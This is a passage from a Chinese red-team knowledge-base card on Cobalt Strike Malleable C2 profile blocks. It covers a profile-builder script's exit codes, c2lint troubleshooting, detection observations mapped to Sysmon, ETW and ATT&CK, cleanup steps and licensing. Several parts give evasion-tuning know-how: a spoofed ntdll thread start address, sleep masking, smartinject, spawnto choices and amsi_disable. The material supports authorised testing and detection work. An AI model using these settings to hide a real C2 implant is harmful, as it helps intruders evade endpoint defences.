| `--selftest` | 默认骨架无 `ERROR`；能识别 `smart_inject` 与缺失 `print`；URI/分配器/超长 `spawnto` 被拒绝；`stdout` 输出 `selftest: 6/6 passed` | 0（`E_OK`）；任一子项失败退出 3（`E_VERIFY`，`selftest.failed`） |
| 正常渲染与 `--emit-profile` | 四层合并、替换五个模板变量、结构检查通过，profile 文本写 `stdout`，日志写 `stderr` | 0（`E_OK`） |
| 未知命令行参数、缺值或多余位置参数 | `parse_args` 直接拒绝，不读配置 | 1（`E_ARG`） |
| 显式 `--config`/`CSKF_CONFIG` 不存在或不可读 | 不继续合并；拒绝访问归权限错误 | 1（`E_ARG`）或 4（`E_PERM`） |
| 默认 `./cskf.json` 不存在 | 记 `config.missing` `WARN`，跳过文件层使用默认值 | 0（若其余校验通过） |
| JSON 语法错误、BOM、非 UTF-8、重复键、空文件、顶层非对象、超 1 MiB | `load_json_config` 拒绝，不进入渲染 | 3（`E_JSON`） |
| 字段类型不符（如 `sleep_mask` 为字符串或 `allocator` 为数字）或 `CSKF_SLEEP_MASK` 非布尔字面量 | `resolve_config` 拒绝并记 `fatal` | 3（`E_VERIFY`） |
| `log_level`/`allocator` 非枚举、URI 不以 `/` 开头或含 `?`/`#`/空格/`//`、`spawnto_exe` 为空/超 63 字符/不含 `.exe`、命令行 `--sleep-mask` 非法 | 参数/格式校验失败 | 1（`E_ARG`） |
| 渲染后结构错误（花括号、分号、引号、非法转义、缺块、缺 `print`、`process-inject` 内出现 `strrep`、`smart_inject` 拼写、URI 复检失败等） | `profile.verify` `ERROR` 记首条错误，随后 `fatal`；不输出 profile | 3（`E_VERIFY`） |
| 未知 JSON 字段、`http-stager` 两个 URI 相同、`post-ex` 使用 `threadhint`、`keylogger` 非常见值、`amsi_disable` 被许可版本判弃用 | 脚本给 `WARN`（`profile.warn` 或 `config.*`）；`c2lint`/teamserver 行为以许可版本为准 | 脚本仍可退出 0；按提示决定是否修正 |
| `c2lint` 报未知键、缺必需项、符号/偏移不认可、版本不支持某选项，或 teamserver 拒绝加载 | `c2lint` 输出 `[-]` 并非 0 退出；teamserver 启动报 profile 解析错误 | 修正 profile 或按许可版本文档调整后重跑；不修改、不绕过 `c2lint`/teamserver |
| 在无授权副本或第三方二进制上运行 `c2lint` | 违反许可且无法保证版本一致 | 只用自有许可副本；本卡不提供替代校验器 |

`c2lint` 失败分支的常见定位（按公开资料整理，实际文字随 4.x 版本不同）：`smart_inject` 等未知键会报未知选项，改回 `smartinject`；`thread_hint`/`threadhint` 以版本接受者为准，两者择一；`stage`/`post-ex` 的 `cleanup` 仅 CS 4.9+ 支持，旧版本注释掉；`transform` 在 `process-inject` 内写 `strrep` 会被拒，改用 `prepend`/`append`；`http-stager.server.output` 未以 `print` 终止或使用 `mask`/`base64`/`base64url` 会被拒，按公开说明改为 `prepend`/`append`/`print`；`CreateThread "ntdll.dll!RtlUserThreadStart+0x17"` 若因模块/符号写法或偏移不被版本接受，先对照许可版本文档调整 `ntdll.dll!`/`ntdll!` 与 `+0x17`/`+0x42`，或先用无参 `CreateThread;` 验证其余配置；`spawnto` 超过 63 字符按报错缩短；缺少 `http-get`/`http-post` 时 `c2lint` 可能提示使用默认事务或建议补全，合并 R-C2X-13 的块后再整体校验。

## 对应检测观测

以下为写卡时按库内 [检测映射](../../C2流量与协议特征/检测映射.md) 第 2.2、2.4、3、4 节、[机制与源码拆解](../../C2流量与协议特征/机制与源码拆解.md) 第 3 节、[T1055 进程注入子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[睡眠混淆与内存加密检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 整理的观测点，未在隔离靶场实测；规则名、字段名与阈值**写卡时回填**，以目标版本的遥测与抓包为准。

- **staging 请求与下载体（`http-stager` + `host_stage`）**：`host_stage "true"` 时，首次访问或 stager 阶段会出现对 `uri_x86`/`uri_x64`（示例 `/api/v1/stage/x86`、`/api/v1/stage/x64`）的固定路径 GET，请求头含固定的 `Accept` 与指向本机回环的 `Referer`；响应 `Content-Type` 为配置值（示例 `application/octet-stream`），响应体是 stage 二进制并在首尾带固定 `prepend`/`append` 包裹（示例 `/*`、`*/`，stager 本地剥离），长度通常远大于普通页面；随后才出现 `http-get`/`http-post` 的周期回连。可见于反向代理/重定向器访问日志、Zeek `http.log`、Suricata `eve.json` 的 `http` 字段与抓包；若 `host_stage "false"` 使用 stageless，则无此 staging 请求，不能把「无 staging」当作无 Beacon。对应流量规则方向见 [检测映射](../../C2流量与协议特征/检测映射.md) 第 2.4、3.3 节。
- **`spawnto` 子进程链（`post-ex`）**：Beacon 执行后渗透作业时按 `spawnto_x86`/`spawnto_x64` 启动目标进程（示例 `%windir%\system32\rundll32.exe`）并把 post-ex DLL 注入其中。Sysmon 1（ProcessCreate）可见 `ParentImage` 为 Beacon 或其子进程、`Image` 为配置的 `spawnto` 路径，`CommandLine` 反映配置中的路径与可选参数；安全日志 4688（启用命令行审计时）与 EDR 进程树可交叉验证。公开资料建议避开 `csrss.exe`/`logoff.exe`/`rdpinit.exe`/`bootim.exe`/`smss.exe`/`userinit.exe`/`sppsvc.exe`，但「合法系统工具作为异常父进程的子进程」本身是检测点；`obfuscate`/`smartinject` 改变 post-ex DLL 内存特征但不消除子进程链；`amsi_disable` 与 `keylogger` 涉及 `AmsiScanBuffer` 补丁与 `GetAsyncKeyState`/`SetWindowsHookEx` 使用，需结合 ETW/EDR 的 API 调用与钩子事件核对（具体事件号随产品与 build 变化）。
- **注入入口的线程起始地址与远程线程（`process-inject.execute`）**：`CreateThread "ntdll.dll!RtlUserThreadStart+0x17"` 使自注入线程的起始地址落在 `ntdll!RtlUserThreadStart` 附近而非普通调用方代码；可通过 EDR 线程创建遥测、线程起始地址/栈扫描（Get-InjectedThread 类工具）与 Sysmon 8（`CreateRemoteThread`，仅远程线程）对比。公开 profile 也使用 `ntdll!RtlUserThreadStart+0x42` 等不同偏移，检测应按「线程起始地址位于 ntdll 且接近 `RtlUserThreadStart`、与模块/进程行为不匹配」建模，不写死单一偏移。`CreateRemoteThread`/`RtlCreateUserThread` 触发 Sysmon 8；跨进程注入前通常伴随 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `PROCESS_VM_WRITE` 0x20、`PROCESS_VM_OPERATION` 0x8、`PROCESS_CREATE_THREAD` 0x2 等）；`NtQueueApcThread-s`/`SetThreadContext` 对挂起子进程操作，可观测挂起创建的 post-ex 子进程与后续恢复/上下文设置；`allocator`/`min_alloc`/`startrwx`/`userwx` 与 `prepend` 的 NOP 前缀形成分配大小（示例 17500）、私有可执行页先 RW 后 RX 或 RWX、注入内容开头字节等内存扫描特征（pe-sieve/EDR 私有可执行页扫描）。对应机制与字段见 [T1055 进程注入子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 与 [检测映射](../../C2流量与协议特征/检测映射.md) 第 3.2 节。
- **`sleep_mask` 对应的内存加密期扫描（`stage`）**：`sleep_mask "true"` 时 Beacon 在睡眠/等待新连接前混淆自身内存，睡眠窗口内私有页内容不再呈明文 `MZ`/PE 头或明显字符串；连续 `VirtualQuery`/内存扫描（pe-sieve、EDR 定时扫描）可见同一区域的熵值、头特征与页保护在「活跃明文 → 睡眠混淆 → 唤醒明文」间变化；`userwx "false"` 使最终页为 RX 而非 RWX，`obfuscate`/`stomppe`/`compile_time`/`stringw` 改变加载后内存镜像头与常量，`transform` 的 `prepend`/`strrep` 改变 rDLL 起始字节或字符串。Sysmon 没有通用的「内存页加密/页保护切换」事件，需 ETW-TI `Microsoft-Windows-Threat-Intelligence` 的 `NtProtectVirtualMemory` 等事件（字段与消费权限随 build 变化，见 [Ekko计时器](../../../../检测响应/免杀与终端规避/代码卡/规避/sleep/Ekko计时器.md) 与 [睡眠混淆与内存加密检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)）；误报来自 JIT、压缩缓存与合法加密内存，需按时间窗与进程基线比对。
- **配置文本与团队服务器侧**：profile 文本保存在操作者/团队服务器主机的文件系统中，或在命令行/加载日志中出现，可按 [检测映射](../../C2流量与协议特征/检测映射.md) 第 3.1 节的字段共现思路做 YARA/文件扫描：同一文件或同一 `c2lint` 输出中同时出现 `http-stager`、`uri_x86`、`stage`、`sleep_mask`、`process-inject`、`execute`、`RtlUserThreadStart`、`post-ex`、`spawnto_x86`、`smartinject` 等关键字；Sysmon 11（FileCreate）与 EDR 文件扫描可记录 profile 文件落盘，但对手可能在临时目录替换占位符后即删除，需与网络侧特征关联。profile 本身不加密、不伪装文件内容。
- **跨层关联与盲区**：staging 固定 URI/头 + 周期 HTTP 回连 + `spawnto` 异常子进程 + ntdll 附近线程起始地址 + 睡眠期内存熵变，任一单层都可能有合法解释；应把时间戳对齐后按「同一主机/进程」关联，且不要忽略 `host_stage "false"`、`sleep_mask "false"`、`spawnto` 改为其他合法进程等配置变化。TLS/JA3/JA4 指纹与 HTTP 头/URI 外观由 R-C2X-13/R-C2X-91 覆盖；主机侧 Sysmon 无内存扫描全量事件，EDR/ETW-TI 覆盖范围以授权测试环境核对。规则名与阈值**写卡时回填**。
- **ATT&CK 回填**：`T1071.001`（Application Layer Protocol: Web Protocols，命令与控制战术，<https://attack.mitre.org/techniques/T1071/001/>；对应 `http-stager` 的 HTTP 下载与后续 HTTP 回连）、`T1055`（Process Injection，防御规避/权限提升战术，<https://attack.mitre.org/techniques/T1055/>；对应 `process-inject` 与 `post-ex` 的注入行为；细分技术见 [T1055 对照](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)）、`T1620`（Reflective Code Loading，防御规避战术，<https://attack.mitre.org/techniques/T1620/>；对应 `stage` 的反射加载与内存混淆；另见 [T1620 与 T1106 注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)）。库内本卡专属规则映射条目与具体规则名**写卡时回填**。

## 清理与回滚

- 停止 teamserver 与监听器：在运行 teamserver 的终端按 Ctrl+C，或结束自建进程；用 `ss -ltnp`/`netstat -ano` 核对 50050 管理端口与本次监听端口不再监听，客户端不再有 Beacon 回连。
- 删除临时 profile 与配置：删除系统临时目录中的 `inject-post.profile`、替换后的 profile 副本、临时 `cskf.json`、`c2lint` 输出记录与重定向的 JSONL 日志；确认仓库与共享目录中只保留本卡 Markdown，没有含靶场真实值的 profile、配置文件或日志。
- 删除脚本运行产物：删除 `__pycache__/` 与 `.pyc` 产物（`rm -rf __pycache__` 或 PowerShell `Remove-Item -Recurse -Force __pycache__`）；不提交编译/生成产物。
- 清理 teamserver 运行目录：删除本次启动生成的日志、`.cobaltstrike` 数据目录、`https-certificate` 相关 keystore/证书、生成的 payload、`c2lint` 临时文件和下载的 stage 副本（按许可版本实际生成物核对）；不要在清理时删除许可文件或原有团队数据。
- 恢复环境与配置：若临时设置过 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_STAGER_URI_*`、`CSKF_SPAWNTO_EXE`、`CSKF_ALLOCATOR`、`CSKF_SLEEP_MASK`，在当前 shell 清除（Bash `unset CSKF_*`；PowerShell `Remove-Item Env:CSKF_*`）；若改过 `host_stage` 或合并过 R-C2X-13 块，恢复原 profile；删除靶场测试域名解析、自签证书与导入的测试 CA，恢复重定向器/防火墙规则到实验前状态。
- 复验方法：重新执行 `python profile_inject_builder.py --selftest` 确认 6/6 通过；确认临时 profile 目录不存在、`cskf.json`/日志已删除、端口无监听、Beacon 进程与 post-ex 子进程不再运行；用实验前快照恢复测试虚拟机并核对事件采集配置（Sysmon/ETW）回到基点。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（代码卡卡头、代码单元分段、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines、退出码与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-90 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（`profile/` 导航；本次按限制只写卡文件，未改 README 与交接清单）。
- [Malleable C2 Profile：http-get 与 http-post 块](MalleableHTTP块.md)（R-C2X-13）：`http-get`/`http-post`、全局 `sleeptime`/`jitter`/`useragent`、`http-config` 与 `c2lint` 输出示意；本卡的 `http-stager` 与它联动，不重复其内容。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（第 2.2/2.4/3/4 节）、[机制与源码拆解](../../C2流量与协议特征/机制与源码拆解.md)（第 3 节 Malleable C2 profile）、[Malleable C2 jQuery profile 注释](../../C2流量与协议特征/拆解注释/Malleable-C2-jQuery-profile注释.md)、[控制通道的审计、隔离、可停止性与检测关联](../../控制通道审计隔离与停止条件.md)。
- 库内归档的上游原文（仅作语法与键名核对，未复制其完整 profile 内容到本卡示例）：[MalleableExplained.md](../../C2流量与协议特征/上游原文/malleable-c2-threatexpress/MalleableExplained.md)、[jquery-c2.4.9.profile](../../C2流量与协议特征/上游原文/malleable-c2-threatexpress/jquery-c2.4.9.profile)（threatexpress/malleable-c2，commit `a08f7b2c0e9ad70fc5bdbda5acac97b1152d54b8`，GPL-3.0；本卡只引用其键名与语义说明）。
- [T1055 进程注入子技术对照与关键命令注释](../../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)、[睡眠混淆与内存加密检测映射](../../../../检测响应/终端检测机制深挖/睡眠混淆与内存加密/检测映射.md)、[Ekko 计时器睡眠混淆代码卡](../../../../检测响应/免杀与终端规避/代码卡/规避/sleep/Ekko计时器.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：注入入口、反射加载、睡眠期内存扫描与主机事件的观测依据。

### 公开文档与上游出处（取得日期 2026-12-23；库内规范取得日期 2026-12-22）

| 来源 | URL 或库内版本 | 核对内容 |
| --- | --- | --- |
| Cobalt Strike：Malleable C2 | <https://www.cobaltstrike.com/features/malleable-c2> | Malleable C2 用于设定回连节奏与流量外观；`c2lint` 随 Cobalt Strike 分发并做语法、检查与单元测试 |
| Cobalt-Strike/Malleable-C2-Profiles 仓库 | <https://github.com/Cobalt-Strike/Malleable-C2-Profiles> | 官方 profile 集合与 reference profile；本卡键名按库内归档 4.9 风格 profile 与公开语法核对，未复制完整模板 |
| threatexpress/malleable-c2：MalleableExplained.md、jquery-c2.4.9.profile | 库内归档 commit `a08f7b2c0e9ad70fc5bdbda5acac97b1152d54b8`；<https://github.com/threatexpress/malleable-c2> | `stage`（`sleep_mask`/`userwx`/`cleanup`/`obfuscate`/`stomppe`/`compile_time`/`stringw`/`transform`）、`process-inject`（`allocator`/`min_alloc`/`startrwx`/`userwx`/`execute`）、`post-ex`（`spawnto`/`smartinject`/`amsi_disable`/`keylogger`/`thread_hint` 与 `threadhint` 差异、`cleanup`）、`http-stager`（`uri_x86`/`uri_x64`、`client`/`server`、`output` 限制） |
| MITRE ATT&CK：T1071.001 | <https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol: Web Protocols；用于 `http-stager` 与 HTTP Beacon 回连的 ATT&CK 归类 |
| MITRE ATT&CK：T1055 | <https://attack.mitre.org/techniques/T1055/> | Process Injection；用于 `process-inject`/`post-ex` 注入行为归类 |
| MITRE ATT&CK：T1620 | <https://attack.mitre.org/techniques/T1620/> | Reflective Code Loading；用于 `stage` 内存加载与混淆行为归类 |

本次未联网重新抓取外部页面，键名与行为按库内归档的公开 profile/说明和公开语法整理；`c2lint` 未在本机运行，其输出格式与退出行为以授权版本实际结果为准。

### 许可

Cobalt Strike 及其 `c2lint`、teamserver、Beacon 为商业软件与各自发布方所有，使用需有效许可；本卡不复制、不分发其二进制、`c2lint`、许可文件或完整商业 profile。库内 threatexpress 归档按 GPL-3.0 保存，仅作键名与语义对照，未把其 profile 内容并入本卡示例。本卡的块骨架模板、Python 辅助脚本与说明文字为项目原创内容，采用 MIT 许可，编写日期 2026-12-23。示例中的 `127.0.0.1`、`/api/v1/stage/x86`、`/api/v1/stage/x64`、`%windir%\system32\rundll32.exe`、`NtMapViewOfSection` 等均为隔离靶场默认值或占位值；文中不含真实 C2 地址、域名、令牌、凭据与密钥。

取得日期：2026-12-23。
